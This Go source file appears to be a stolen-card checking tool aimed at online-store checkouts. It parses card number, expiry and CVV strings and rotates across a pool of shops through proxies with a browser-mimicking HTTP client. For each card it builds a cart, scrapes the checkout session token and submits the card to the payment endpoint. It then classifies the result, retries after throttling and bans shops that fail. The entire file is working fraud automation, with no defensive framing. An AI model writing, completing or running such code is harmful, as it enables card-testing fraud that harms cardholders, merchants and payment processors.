package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"regexp"
	"strings"
	"time"

	fhttp "github.com/bogdanfinn/fhttp"
)

type Card struct {
	Raw    string
	Number string
	Month  string
	Year   string
	CVV    string
}

func ParseCard(raw string) (Card, error) {
	parts := strings.Split(strings.TrimSpace(raw), "|")
	if len(parts) != 4 {
		return Card{}, fmt.Errorf("expect 4 parts, got %d", len(parts))
	}
	num := strings.TrimSpace(parts[0])
	mm := strings.TrimSpace(parts[1])
	yy := strings.TrimSpace(parts[2])
	cvv := strings.TrimSpace(parts[3])
	if len(num) < 12 || len(num) > 19 {
		return Card{}, errors.New("bad number length")
	}
	if len(mm) != 2 || len(yy) < 2 || len(cvv) < 3 {
		return Card{}, errors.New("bad expiry/cvv")
	}
	if len(yy) == 2 {
		yy = "20" + yy
	}
	return Card{Raw: raw, Number: num, Month: mm, Year: yy, CVV: cvv}, nil
}

func RunCheck(cfg CheckConfig) (*CheckResult, error) {
	shopBase := normalizeShopBase(cfg.Shop)
	if shopBase == "" {
		return nil, errors.New("empty shop")
	}

	client, err := newClient(cfg.Proxy)
	if err != nil {
		return nil, fmt.Errorf("client: %w", err)
	}
	s := &CheckSession{
		Config:   cfg,
		ShopBase: shopBase,
		Client:   client,
	}

	ctx, cancel := context.WithTimeout(context.Background(), 90*time.Second)
	defer cancel()

	if err := warmup(ctx, s); err != nil {
		return nil, fmt.Errorf("warmup: %w", err)
	}
	if err := addToCart(ctx, s); err != nil {
		return nil, fmt.Errorf("cart_add: %w", err)
	}
	if err := reachCheckout(ctx, s); err != nil {
		return nil, fmt.Errorf("checkout: %w", err)
	}

	var neg negotiateResult
	vars := buildNegotiateVars(s)
	for attempt := 1; attempt <= 3; attempt++ {
		raw, code, err := postGraphQL(ctx, s, queryProposal, vars)
		if err != nil {
			return nil, fmt.Errorf("negotiate net (http %d): %w", code, err)
		}
		neg = parseNegotiate(raw)
		if neg.Throttled {
			logf("[THROTTLE] card=%s poll=%ds attempt=%d", last4(cfg.Card.Number), neg.PollAfter, attempt)
			time.Sleep(time.Duration(neg.PollAfter) * time.Second)
			vars["queueToken"] = neg.QueueToken
			vars["checkpointData"] = neg.CheckpointData
			continue
		}
		break
	}
	if neg.Throttled {
		return &CheckResult{
			Card:        cfg.Card.Raw,
			Status:      "RETRY",
			Reason:      "throttled_after_retries",
			RawStatus:   "Throttled",
			Price:       neg.Price,
			PriceSource: neg.PriceSource,
		}, nil
	}
	if neg.Challenge {
		return &CheckResult{
			Card:        cfg.Card.Raw,
			Status:      "CHALLENGE",
			Reason:      neg.RedirectURL,
			RawStatus:   "CheckpointDenied",
			PriceSource: "none",
		}, nil
	}
	if neg.Warn != "" && !neg.Price.Valid() {
		logf("[NEGOTIATE-WARN] card=%s warn=%s", last4(cfg.Card.Number), neg.Warn)
	}
	if neg.Price.Valid() {
		s.Price = neg.Price
		s.PriceSource = neg.PriceSource
	}
	s.Checkpoint = neg.CheckpointData
	s.QueueToken = neg.QueueToken

	if !s.Price.Valid() {
		if m, err := cartFallbackPrice(ctx, s); err == nil {
			s.Price, s.PriceSource = m, "cart_js"
		}
	}

	tok, err := newUUIDv4()
	if err != nil {
		return nil, fmt.Errorf("uuid: %w", err)
	}
	s.AttemptToken = tok

	submitInput := buildSubmitInput(s, cfg.Card)
	raw, code, err := runSubmit(ctx, s, submitInput)
	if err != nil {
		return &CheckResult{
			Card:        cfg.Card.Raw,
			Status:      "ERROR",
			Reason:      fmt.Sprintf("submit_http_%d: %v", code, err),
			Price:       s.Price,
			PriceSource: s.PriceSource,
		}, nil
	}

	status, reason, rawStatus, receipt := classifySubmit(s, raw)
	logRawIfBad(status, raw)

	res := &CheckResult{
		Card:        cfg.Card.Raw,
		Status:      status,
		Reason:      reason,
		RawStatus:   rawStatus,
		Price:       s.Price,
		PriceSource: s.PriceSource,
	}
	if receipt != nil {
		res.ReceiptID = receipt.ID
		res.OrderStatusURL = receipt.OrderStatusPage
	}
	if !res.Price.Valid() {
		if m, err := cartFallbackPrice(ctx, s); err == nil {
			res.Price, res.PriceSource = m, "cart_js"
		}
	}
	return res, nil
}

// RunCheckWithRotation — pool se site pick, variant auto-discover, price cap ban,
// products_unavailable par permanent ban, ek request me site repeat nahi hoti.
func RunCheckWithRotation(cfg CheckConfig) (*CheckResult, error) {
	shopExplicit := strings.TrimSpace(cfg.Shop) != ""

	if shopExplicit && sitePool.IsBanned(cfg.Shop) {
		return &CheckResult{
			Card:   cfg.Card.Raw,
			Status: "ERROR",
			Reason: "shop_banned:" + normalizeHost(cfg.Shop),
		}, nil
	}

	var lastRes *CheckResult
	var lastErr error
	var attempted []string

	for attempt := 1; attempt <= maxRetries; attempt++ {
		if !shopExplicit {
			var entry SiteEntry
			ok := false
			for i := 0; i < 10; i++ {
				e, got := sitePool.Pick()
				if !got {
					break
				}
				alreadyTried := false
				for _, s := range attempted {
					if s == e.Host {
						alreadyTried = true
						break
					}
				}
				if !alreadyTried {
					entry = e
					ok = true
					break
				}
			}
			if !ok {
				if lastRes != nil {
					return lastRes, nil
				}
				if lastErr != nil {
					return nil, fmt.Errorf("no fresh sites (last: %w)", lastErr)
				}
				return nil, errors.New("no active sites left in pool")
			}
			cfg.Shop = entry.Host
			cfg.Variant = entry.Variant
			attempted = append(attempted, entry.Host)
		}

		if strings.TrimSpace(cfg.Variant) == "" {
			rctx, rcancel := context.WithTimeout(context.Background(), 30*time.Second)
			v, err := ResolveVariant(rctx, cfg.Shop, cfg.Proxy)
			rcancel()
			if err != nil {
				lastErr = fmt.Errorf("resolve variant %s: %w", cfg.Shop, err)
				logf("[ROTATE] attempt=%d shop=%s resolve_err=%v", attempt, cfg.Shop, err)

				if errors.Is(err, ErrProductsUnavailable) {
					sitePool.Ban(cfg.Shop, "products_unavailable")
				}

				if attempt < maxRetries && !shopExplicit {
					continue
				}
				if lastRes != nil {
					return lastRes, nil
				}
				return nil, lastErr
			}
			cfg.Variant = v
		}

		res, err := RunCheck(cfg)
		if err != nil {
			lastErr = err
			InvalidateProductCache(cfg.Shop)
			logf("[ROTATE] attempt=%d shop=%s err=%v", attempt, cfg.Shop, err)
			if attempt < maxRetries && !shopExplicit {
				continue
			}
			if lastRes != nil {
				return lastRes, nil
			}
			return nil, err
		}

		lastRes = res

		if banned, reason := checkPriceCap(res.Price); banned {
			sitePool.Ban(cfg.Shop, reason)
			logf("[ROTATE] attempt=%d shop=%s banned=%s", attempt, cfg.Shop, reason)
			if attempt < maxRetries && !shopExplicit {
				continue
			}
			return res, nil
		}

		return res, nil
	}

	if lastRes != nil {
		return lastRes, nil
	}
	if lastErr != nil {
		return nil, fmt.Errorf("all %d attempts failed: %w", maxRetries, lastErr)
	}
	return nil, errors.New("no result")
}

func logRawIfBad(status string, raw []byte) {
	switch status {
	case "ERROR", "CHALLENGE", "PARSE_ERROR", "UNKNOWN", "UNKNOWN_RECEIPT":
		n := 512
		if len(raw) < n {
			n = len(raw)
		}
		logf("[RAW %s] %s", status, string(raw[:n]))
	}
}

func last4(s string) string {
	if len(s) <= 4 {
		return s
	}
	return s[len(s)-4:]
}

// warmup — primes cookies on / and /cart. 403/429 = proxy blocked, fail fast.
func warmup(ctx context.Context, s *CheckSession) error {
	for _, path := range []string{"/", "/cart"} {
		req, err := fhttp.NewRequestWithContext(ctx, fhttp.MethodGet, s.ShopBase+path, nil)
		if err != nil {
			return err
		}
		setProfileHeaders(req)
		resp, err := s.Client.Do(req)
		if err != nil {
			return err
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()

		if resp.StatusCode == 403 || resp.StatusCode == 429 {
			return fmt.Errorf("warmup %s status %d (proxy blocked)", path, resp.StatusCode)
		}
	}
	return nil
}

func addToCart(ctx context.Context, s *CheckSession) error {
	payload := map[string]any{
		"items": []map[string]any{
			{
				"id":       jsonNumber(s.Config.Variant),
				"quantity": jsonNumber(s.Config.Quantity),
			},
		},
	}
	buf, _ := json.Marshal(payload)
	req, err := fhttp.NewRequestWithContext(ctx, fhttp.MethodPost, s.ShopBase+"/cart/add.js", bytes.NewReader(buf))
	if err != nil {
		return err
	}
	setXHRHeaders(req)
	req.Header.Set("Referer", s.ShopBase+"/")
	req.Header.Set("Origin", s.ShopBase)

	resp, err := s.Client.Do(req)
	if err != nil {
		return err
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode >= 400 {
		return fmt.Errorf("cart/add.js %d: %s", resp.StatusCode, truncStr(string(body), 300))
	}
	return nil
}

var (
	reSerializedSession    = regexp.MustCompile(`<meta[^>]+name="serialized-session"[^>]+content="([^"]+)"`)
	reMetaCheckoutToken    = regexp.MustCompile(`<meta[^>]+name="checkout-session-token"[^>]+content="([^"]+)"`)
	reCheckoutSessionToken = regexp.MustCompile(`"sessionToken"\s*:\s*"([A-Za-z0-9_\-\.]{20,})"`)
	reCheckoutPath         = regexp.MustCompile(`/checkouts/(?:cn/)?([A-Za-z0-9_\-]{20,})`)
)

func reachCheckout(ctx context.Context, s *CheckSession) error {
	req, err := fhttp.NewRequestWithContext(ctx, fhttp.MethodGet, s.ShopBase+"/checkout", nil)
	if err != nil {
		return err
	}
	setProfileHeaders(req)
	req.Header.Set("Referer", s.ShopBase+"/cart")
	resp, err := s.Client.Do(req)
	if err != nil {
		return err
	}
	body, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if err != nil {
		return err
	}
	html := string(body)

	if m := reSerializedSession.FindStringSubmatch(html); len(m) > 1 {
		s.SessionToken = strings.TrimSpace(m[1])
	}
	if s.SessionToken == "" {
		if m := reMetaCheckoutToken.FindStringSubmatch(html); len(m) > 1 {
			s.SessionToken = strings.TrimSpace(m[1])
		}
	}
	if s.SessionToken == "" {
		if m := reCheckoutSessionToken.FindStringSubmatch(html); len(m) > 1 {
			s.SessionToken = strings.TrimSpace(m[1])
		}
	}
	if s.SessionToken == "" && resp.Request != nil && resp.Request.URL != nil {
		if m := reCheckoutPath.FindStringSubmatch(resp.Request.URL.Path); len(m) > 1 {
			s.SessionToken = strings.TrimSpace(m[1])
		}
	}
	if s.SessionToken == "" {
		return fmt.Errorf("could not extract checkout session token (html bytes=%d)", len(html))
	}
	return nil
}

func buildNegotiateVars(s *CheckSession) map[string]any {
	return map[string]any{
		"sessionInput": map[string]any{
			"token": s.SessionToken,
		},
		"merchandise": map[string]any{
			"lines": []map[string]any{
				{
					"merchandise": map[string]any{"variantId": s.Config.Variant},
					"quantity": map[string]any{
						"items": []map[string]any{{"value": jsonNumber(s.Config.Quantity)}},
					},
				},
			},
		},
		"checkpointData": s.Checkpoint,
		"queueToken":     s.QueueToken,
	}
}

func buildSubmitInput(s *CheckSession, c Card) map[string]any {
	return map[string]any{
		"sessionToken":   s.SessionToken,
		"checkpointData": s.Checkpoint,
		"queueToken":     s.QueueToken,
		"payment": map[string]any{
			"paymentLines": []map[string]any{
				{
					"paymentMethod": map[string]any{
						"directPaymentMethod": map[string]any{
							"sessionId":               s.SessionToken,
							"paymentMethodIdentifier": "credit_card",
							"creditCard": map[string]any{
								"number":            c.Number,
								"month":             c.Month,
								"year":              c.Year,
								"verificationValue": c.CVV,
								"name":              "John Doe",
							},
						},
					},
				},
			},
		},
	}
}

func cartFallbackPrice(ctx context.Context, s *CheckSession) (Money, error) {
	req, err := fhttp.NewRequestWithContext(ctx, fhttp.MethodGet, s.ShopBase+"/cart.js", nil)
	if err != nil {
		return Money{}, err
	}
	setXHRHeaders(req)
	req.Header.Set("Referer", s.ShopBase+"/")
	req.Header.Set("Accept", "application/json")
	resp, err := s.Client.Do(req)
	if err != nil {
		return Money{}, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != 200 {
		return Money{}, fmt.Errorf("cart.js %d", resp.StatusCode)
	}
	var cart struct {
		TotalPrice float64 `json:"total_price"`
		Currency   string  `json:"currency"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&cart); err != nil {
		return Money{}, err
	}
	if cart.TotalPrice <= 0 || cart.Currency == "" {
		return Money{}, errors.New("cart empty")
	}
	return Money{
		Amount:   fmt.Sprintf("%.2f", cart.TotalPrice/100.0),
		Currency: strings.ToUpper(cart.Currency),
	}, nil
}

func jsonNumber(s string) json.Number {
	return json.Number(strings.TrimSpace(s))
}

func truncStr(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
